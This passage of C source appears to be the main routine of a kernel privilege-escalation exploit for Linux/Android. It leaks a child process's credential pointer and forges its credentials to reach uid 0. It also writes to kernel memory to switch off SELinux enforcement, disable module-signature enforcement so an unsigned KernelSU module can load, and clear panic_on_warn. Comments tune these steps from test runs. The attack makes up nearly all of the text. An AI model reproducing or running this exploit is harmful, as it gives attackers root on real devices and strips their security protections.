        logf("[-] layout: no allocatable layout\n");
        return 4;
    }
    logf("[+] pid=%d cpu=%d (victim)\n", getpid(), g_cpus.victim);
    trace_buffer_prepare();
    enable_events();
    kick_rss();
    usleep(50000);

    if (init_page_ids(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage)
        write_ksu_script();
    ensure_pool();
    ensure_raw();

    unsigned long long fake_cred_a = 0; /* the verified-repair target */

    if (!g_fake_stage)
    {
        struct plant_res r;

        /* Untag the victim before its first credential write. Fail closed:
         * parking without the go byte leaves the child paused. */
        if (vrko_clear_child(raw, release))
            park_forever("vr.ko tag clear failed");
        memset(&r, 0, sizeof(r));
        {
            struct timer_timing last = {0};
            int last_miss = 0;

            for (int a = 0; a < 3 && !r.ok; a++)
            {
                logf("[+] plant attempt %d/3\n", a + 1);
                run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
                if (!r.ok && r.retry && r.timing_miss)
                {
                    last = r.timing;
                    last_miss = 1;
                    if (r.timing.hold_unreturned)
                        break;
                    (void)timing_after_reject(&r, NULL, NULL);
                }
                else if (!r.ok)
                {
                    last_miss = 0;
                }
            }
            if (!r.ok && last_miss)
                log_timing_terminal(&last);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        /* Before the pointer write: with the fake cred in place the child's
         * first report syscall returns euid 0 and a tagged task is killed. */
        if (vrko_clear_child(raw, release))
            park_forever("vr.ko tag clear failed");
        memset(&fc, 0, sizeof(fc));
        /*
         * The self-parent erase takes the RB_EMPTY_NODE WARN; the target
         * kernel keeps panic_on_warn at 0.  The sysctl is only readable after
         * SELinux is off, so the WARN cannot be gated before this plant.
         *
         * Point task->cred at the reclaimed page.  The fake cred starts at
         * the stale node address; rb_erase dirties uid/gid with the target,
         * so one zero write repairs them.  suid/sgid keep the rb_left
         * target; the fake cred's full CAP_SETUID and euid 0 make that
         * irrelevant for the fork/exec handoff.
         */
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc, NULL, NULL))
            park_forever("fake cred write failed");
        if (!g_slide)
            park_forever("no KASLR slide");
        fake_cred_a = fc.A;
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        {
            /* An 8-byte pointer store AT selinux_state.enforcing (not a zero
             * store starting 7 bytes before the struct, which corrupted the
             * preceding symbol on 5.15.194). The value clears enforcing, keeps
             * initialized's bit 0 set, and its other bytes (checkreqprot,
             * policycap[]) are repaired by the stage script's policy reload. */
            const unsigned long long base =
                SELINUX_STATE_STATIC + g_slide;
            const unsigned long long st =
                base + g_selinux_enforcing_off;
            int sel_ok = 0;

            logf("[+] selinux ptr write state=%#llx target=%#llx "
                 "enforce@%u init@%u\n", base, st,
                 g_selinux_enforcing_off, g_selinux_initialized_off);
            for (int a = 0; a < 3 && !sel_ok; a++)
            {
                if (stage_write(st, 3, "selinux_ptr", raw, NULL, probe_enforce_off, NULL))
                {
                    /* Every plant in this round drew an even-initialized page
                     * (byte 2 of the page-derived pointer): a fresh round of
                     * attempts redraws the slab page. */
                    logf("[!] selinux ptr round %d exhausted; replanting\n",
                         a + 1);
                    continue;
                }
                sel_ok = read_enforce() == 0;
                if (!sel_ok)
                    logf("[!] selinux still enforcing after the ptr write; "
                         "replanting\n");
            }
            if (!sel_ok)
                park_forever("selinux ptr write failed");
        }
        /* W1s: clear CONFIG_MODULE_SIG_FORCE's sig_enforce with one 8-byte
         * zero write before the handoff script loads the unsigned KSU LKM
         * (the same stage the native backend runs after W1).  The write is
         * only needed when sysfs reads enforced; a missing profile target
         * or an unreadable/missing parameter skips it.  Best-effort like
         * W1s: a miss warns and leaves the handoff its own failure path. */
        if (!SIG_ENFORCE_STATIC)
            logf("[+] sig_enforce target absent; skipping W1s\n");
        else {
            int sig_state = read_sig_enforce_quiet();

            if (sig_state == 1)
            {
                int sig_ok = 0;

                logf("[+] sig_enforce write target=%#llx\n",
                     SIG_ENFORCE_STATIC + g_slide);
                for (int a = 0; a < 3 && !sig_ok; a++)
                {
                    if (stage_write(SIG_ENFORCE_STATIC + g_slide, 0,
                                    "sig_enforce", raw, NULL,
                                    probe_sig_enforce_off, NULL))
                        break;
                    sig_ok = read_sig_enforce_quiet() == 0;
                    if (!sig_ok)
                        logf("[!] sig_enforce still enforced after the write; "
                             "replanting\n");
                }
                if (sig_ok)
                    logf("[+] sig_enforce cleared\n");
                else
                    logf("[!] sig_enforce write did not verify; continuing\n");
            }
            else if (sig_state < 0)
                logf("[!] sig_enforce unreadable; skipping W1s\n");
            else
                logf("[+] sig_enforce not enforced; skipping W1s\n");
        }
        if (read_panic_on_warn() != 0)
        {
            int p_ok = 0;

            for (int a = 0; a < 3 && !p_ok; a++)
            {
                if (stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                                "panic_on_warn", raw, NULL,
                                probe_panic_on_warn_off, NULL))
                    break;
                p_ok = read_panic_on_warn() == 0;
                if (!p_ok)
                    logf("[!] panic_on_warn still set; replanting\n");
            }
            if (!p_ok)
                park_forever("panic_on_warn write failed");
        }
        {
            /* The single blind zero write is
             * repeated N times, or skipped entirely so the child certainly
             * reports the collateral-dirtied uid.  A nonzero/marker *value*
             * is not writable here: the payload's second field must be NULL
             * or a live kernel address (the marker build oopsed in the reap,
             * 2026-11-29). */
            int tries = 1;
            const char *tv = getenv("TIMER_UID_FIX_TRIES");

            if (getenv("TIMER_SKIP_UID_FIX"))
            {
                logf("[+] fake_uid repair skipped (experiment)\n");
                tries = 0;
            }
            else if (tv && atoi(tv) > 0)
                tries = atoi(tv);
            for (int t = 0; t < tries; t++)
            {
                if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL, NULL,
                            NULL))
                    park_forever("fake uid fix failed");
            }
        }
    }
    /* 1 when the child's own report says it reached uid 0; a failed child
     * must not print the hit marker below (2026-11-29: the CN run showed
     * "Root 已就绪" while the child had stayed uid 2000). */
    int child_rooted = 0;
    if (g_fake_stage)
    {
        /*
         * Verified repair: the uid zero
         * write is an unverified plant and a coin flip on 6.6; the child's
         * uid is the readback, so each round replants only when the child
         * still reports a dirty uid.  Round 0 keeps the wake window rule: no
         * log between the last cred write and the release.
         */
        int round = 0;

        for (;;)
        {
            struct child_report rep;
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};
            ssize_t rn = -1;

            if (round == 0)
            {
                /* One channel only: a spin-page child never reads fd 3, so a
                 * pipe byte written here would be the child's first "retry"
                 * and put the rounds out of lock-step (measured, exp6). */
                if (g_wake_page)
                    __atomic_store_n(&g_wake_page[WAKE_GO], 1u,
                                     __ATOMIC_RELEASE);
                else if (write(go_fd, "A", 1) != 1)
                    logf("[!] child wake write failed\n");
            }
            if (poll(&pf, 1, 10000) > 0)
                rn = read(st_fd, &rep, sizeof(rep));
            if (rn != (ssize_t)sizeof(rep) || rep.magic != CHILD_MAGIC)
            {
                logf("[!] child report missing (n=%zd)\n", rn);
                break;
            }
            logf("[+] child verify round=%d uid=%d euid=%d\n", round,
                 rep.uid, rep.euid);
            if (rep.uid == 0)
            {
                child_rooted = 1;
                break;
            }
            if (round + 1 >= UID_VERIFY_ROUNDS)
                break;
            /*
             * The report separates the two misses.  euid != 0: the mode-2
             * plant that points task->cred at the fake page never landed
             * (measured 2026-11-29, exp7: uid=euid=2000 for six rounds), so
             * redo it and then repair the uid it dirties.  euid == 0: the
             * page is installed and only the uid repair missed.
             */
            if (rep.euid != 0)
            {
                struct plant_res r;

                memset(&r, 0, sizeof(r));
                if (stage_write(g_child_task + OFF_TASK_CRED, 2,
                                "fake_cred_retry", raw, &r, NULL, NULL))
                    break;
                fake_cred_a = r.A;
                logf("[+] fake cred retry A=%#llx\n", fake_cred_a);
            }
            if (stage_write(fake_cred_a + CRED_UID_OFF, 0,
                            "fake_uid_retry", raw, NULL, NULL, NULL))
                break;
            if (write(go_fd, "A", 1) != 1)
                break;
            round++;
        }
        close(go_fd);
        close(st_fd);
        logf("[+] cred writes done, child released\n");
    }
    else
    {
        /* The wake is the window: no log line (a stdout write costs
         * milliseconds) between the last cred write and the release, and none
         * between the release and the child's next syscall.  Logged after
         * (2026-11-28, the tcp route's consumer log of the same shape lost the
         * write on every attempt). */
        if (g_wake_page)
            __atomic_store_n(&g_wake_page[WAKE_GO], 1u, __ATOMIC_RELEASE);
        if (write(go_fd, "A", 1) != 1)
            logf("[!] child wake write failed\n");
        close(go_fd);
        logf("[+] cred writes landed, child released\n");
        {
            struct child_report rep;
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};
            ssize_t rn = -1;

            if (poll(&pf, 1, 10000) > 0)
                rn = read(st_fd, &rep, sizeof(rep));
            close(st_fd);
            if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
            {
                logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                     rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                     rep.ruid, rep.reuid, rep.rsuid);
                if (rep.setuid_ret != 0 || rep.reuid != 0)
                    logf("[!] child did not reach euid 0\n");
                else
                    child_rooted = 1;
            }
            else
            {
                logf("[!] child report missing (n=%zd)\n", rn);
            }
        }
    }

    if (g_fake_stage)
    {
        /* The child's SELinux context while it is still alive (SELinux is
         * permissive here, so the read is allowed). */
        char cp[64], cbuf[128];
        int cfd;

        snprintf(cp, sizeof cp, "/proc/%d/attr/current", C);
        cfd = open(cp, O_RDONLY);
        if (cfd >= 0)
        {
            int cn = (int)read(cfd, cbuf, sizeof(cbuf) - 1);

            close(cfd);
            if (cn > 0)
            {
                cbuf[cn] = 0;
                logf("[+] child context=%s\n", cbuf);
            }
            else
                logf("[+] child context read=%d errno=%d\n", cn, errno);
        }
        else
            logf("[+] child context open errno=%d\n", errno);
    }
    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
        {
            logf("[+] child exit status=%#x\n", st);
            /*
             * Decode the child's console log (see its exit-code layout): the
             * stage's post-restore output is denied on this path, so this
             * line is the only place the worker's fate and the denial are
             * visible.  Only when a worker actually ran (child_rooted).
             */
            if (g_fake_stage && child_rooted && WIFEXITED(st))
            {
                int code = WEXITSTATUS(st);
                int denied = (code & 0x80) != 0;
                int sig = (code & 0x40) ? (code & 0x1f) : 0;
                int wcode = (code & 0x40) ? -1 : (code & 0x3f);
                char wtxt[40];

                if (sig)
                    snprintf(wtxt, sizeof wtxt, "killed by signal %d", sig);
                else
                    snprintf(wtxt, sizeof wtxt, "exited with code %d",
                             wcode);
                logf("[+] stage: worker %s; stage output after the restore "
                     "%s\n", wtxt,
                     denied ? "was denied by SELinux"
                            : "was written");
            }
        }
    }
    if (g_fake_stage)
    {
        /* The stage's own post-restore lines are denied by SELinux (the
         * fake-cred SID is checked as u:r:kernel:s0); the parent runs in the
         * shell domain, so it reports the authoritative state instead. */
        logf("[+] stage tail: enforce=%d\n", read_enforce_quiet());
    }
    /* A failed child must not print the hit marker: the parked process holds
     * the page either way, but the app reads "fake cred page held" as a hit
     * (2026-11-29, the CN run showed Root ready with uid=2000). */
    if (g_fake_stage)
    {
        if (!child_rooted)
            park_forever("child did not reach euid 0");
        hold_forever();
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
